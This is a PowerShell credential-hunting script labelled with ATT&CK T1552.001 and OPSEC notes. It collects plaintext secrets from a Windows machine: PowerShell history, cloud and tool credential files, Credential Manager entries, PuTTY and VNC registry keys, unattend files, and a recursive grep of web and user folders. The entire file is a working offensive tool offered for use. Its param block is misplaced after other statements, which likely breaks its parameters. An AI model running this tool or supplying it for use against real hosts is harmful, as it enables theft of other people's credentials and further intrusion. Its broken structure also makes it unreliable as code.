#Requires -Version 5.1
# ATT&CK: T1552.001 - Unsecured Credentials: Credentials in Files
# OPSEC: Triggers 4104 (ScriptBlock logging). Generates high read I/O across the filesystem.
#        Read-only — no files modified. Results may contain sensitive data; use -OutFile to
#        capture to disk only when operationally appropriate.

Set-StrictMode -Version Latest
$ErrorActionPreference = "SilentlyContinue"

param(
    [string[]]$Paths   = @("C:\Users", "C:\inetpub", "C:\xampp", "C:\wamp", "C:\ProgramData", "C:\Windows\Temp"),
    [string]$Pattern   = "password|passwd|secret|token|api.?key|credential|db_pass|connectionstring|pwd",
    [string[]]$Include = @("*.xml","*.ini","*.config","*.conf","*.txt","*.env","*.json","*.yaml","*.yml","*.ps1","*.bat","*.cmd"),
    [string]$OutFile   = "",
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    Credential hunter using Get-ChildItem and Select-String. No external tools required.

.DESCRIPTION
    Searches the filesystem for plaintext credentials across common Windows paths.
    Covers user profile credential stores, browser saved passwords, cloud tool configs,
    PowerShell history, and a configurable text-file pattern grep. All sections run
    independently so partial results are still reported if some paths are inaccessible.

.PARAMETER Paths
    Additional or replacement search paths for the file grep section.
    Default: C:\Users, C:\inetpub, C:\xampp, C:\wamp, C:\ProgramData, C:\Windows\Temp

.PARAMETER Pattern
    Regex pattern for credential grep. Default covers common key names.

.PARAMETER Include
    File extensions to search. Default: xml, ini, config, conf, txt, env, json, yaml, ps1, bat, cmd.

.PARAMETER OutFile
    Optional file to append findings to.

.EXAMPLE
    .\cred_hunt.ps1
    .\cred_hunt.ps1 -Paths C:\inetpub,"C:\Program Files\App"
    .\cred_hunt.ps1 -Pattern "DB_PASSWORD|API_SECRET" -OutFile findings.txt
    .\cred_hunt.ps1 -Include *.config,*.xml -Paths C:\inetpub
#>

function Write-Hit {
    param([string]$Line, [string]$Color = "Green")
    Write-Host $Line -ForegroundColor $Color
    if ($OutFile -ne "") { $Line | Out-File -FilePath $OutFile -Append -Encoding utf8 }
}

# --- PowerShell command history ---
Write-Host "`n[*] PowerShell history files:" -ForegroundColor Cyan
$histPaths = Get-ChildItem "C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -ErrorAction SilentlyContinue
if ($histPaths) {
    foreach ($h in $histPaths) {
        $hits = Select-String -Path $h.FullName -Pattern $Pattern -CaseSensitive:$false -ErrorAction SilentlyContinue
        if ($hits) {
            Write-Hit "[!] $($h.FullName)" -Color Red
            $hits | Select-Object -First 5 | ForEach-Object { Write-Hit "    $($_.Line.Trim())" -Color Red }
        }
    }
} else {
    Write-Host "    [-] None found." -ForegroundColor White
}

# --- Cloud and tool credential files ---
Write-Host "`n[*] Cloud & tool credential files:" -ForegroundColor Cyan
$credFiles = @(
    "C:\Users\*\.aws\credentials",
    "C:\Users\*\.azure\accessTokens.json",
    "C:\Users\*\.docker\config.json",
    "C:\Users\*\AppData\Roaming\gcloud\credentials.db",
    "C:\Users\*\.git-credentials",
    "C:\Users\*\.npmrc",
    "C:\Users\*\AppData\Roaming\FileZilla\recentservers.xml",
    "C:\Users\*\AppData\Roaming\FileZilla\sitemanager.xml"
)
$found = $false
foreach ($pattern_ in $credFiles) {
    Get-ChildItem $pattern_ -ErrorAction SilentlyContinue | ForEach-Object {
        Write-Hit "[!] Found: $($_.FullName)" -Color Red
        $found = $true
    }
}
if (-not $found) { Write-Host "    [-] None found." -ForegroundColor White }

# --- Windows Credential Manager (cmdkey LoLBin) ---
Write-Host "`n[*] Windows Credential Manager (cmdkey /list):" -ForegroundColor Cyan
$cmdkeyOut = & cmdkey /list 2>$null
if ($cmdkeyOut -match "Target:") {
    $cmdkeyOut | Where-Object { $_ -match '\S' } | ForEach-Object { Write-Hit "    [!] $_" -Color Red }
} else {
    Write-Host "    [-] No stored credentials." -ForegroundColor White
}

# --- Registry credential patterns ---
Write-Host "`n[*] Registry credential keys:" -ForegroundColor Cyan
$regPaths = @(
    "HKLM:\SOFTWARE\OpenSSH",
    "HKCU:\SOFTWARE\SimonTatham\PuTTY\Sessions",
    "HKLM:\SOFTWARE\RealVNC",
    "HKLM:\SOFTWARE\TightVNC",
    "HKLM:\SOFTWARE\ORL\WinVNC3"
)
$regFound = $false
foreach ($regPath in $regPaths) {
    if (Test-Path $regPath) {
        Write-Hit "[!] Registry path exists: $regPath" -Color Red
        Get-ItemProperty -Path $regPath -ErrorAction SilentlyContinue |
            Select-Object -ExcludeProperty PSPath,PSParentPath,PSChildName,PSProvider,PSDrive |
            Format-List | Out-String | ForEach-Object { Write-Hit "    $_" -Color Yellow }
        $regFound = $true
    }
}
if (-not $regFound) { Write-Host "    [-] No known credential registry keys found." -ForegroundColor White }

# --- Unattend / sysprep files ---
Write-Host "`n[*] Unattend and sysprep files:" -ForegroundColor Cyan
$unattendPaths = @(
    "C:\Windows\Panther\Unattend.xml",
    "C:\Windows\Panther\Unattended.xml",
    "C:\Windows\System32\sysprep\sysprep.xml",
    "C:\Windows\System32\sysprep\Panther\unattend.xml",
    "C:\unattend.xml",
    "C:\autounattend.xml"
)
$unattendFound = $false
foreach ($f in $unattendPaths) {
    if (Test-Path $f) {
        Write-Hit "[!] Found: $f" -Color Red
        Select-String -Path $f -Pattern "Password|AdminPassword|AutoLogon" -CaseSensitive:$false |
            Select-Object -First 5 | ForEach-Object { Write-Hit "    $($_.Line.Trim())" -Color Red }
        $unattendFound = $true
    }
}
if (-not $unattendFound) { Write-Host "    [-] None found." -ForegroundColor White }

# --- File system grep ---
Write-Host "`n[*] Grepping files for credential patterns:" -ForegroundColor Cyan
Write-Host "    Paths  : $($Paths -join ', ')" -ForegroundColor White
Write-Host "    Pattern: $Pattern" -ForegroundColor White

foreach ($searchPath in $Paths) {
    if (-not (Test-Path $searchPath)) { continue }
    Get-ChildItem -Path $searchPath -Recurse -Include $Include -File -ErrorAction SilentlyContinue |
        ForEach-Object {
            $hits = Select-String -Path $_.FullName -Pattern $Pattern -CaseSensitive:$false -ErrorAction SilentlyContinue
            if ($hits) {
                Write-Hit "[+] $($_.FullName)" -Color Green
                $hits | Select-Object -First 3 | ForEach-Object { Write-Hit "    $($_.Line.Trim())" -Color Green }
            }
        }
}

Write-Host "`n[*] Done." -ForegroundColor Cyan
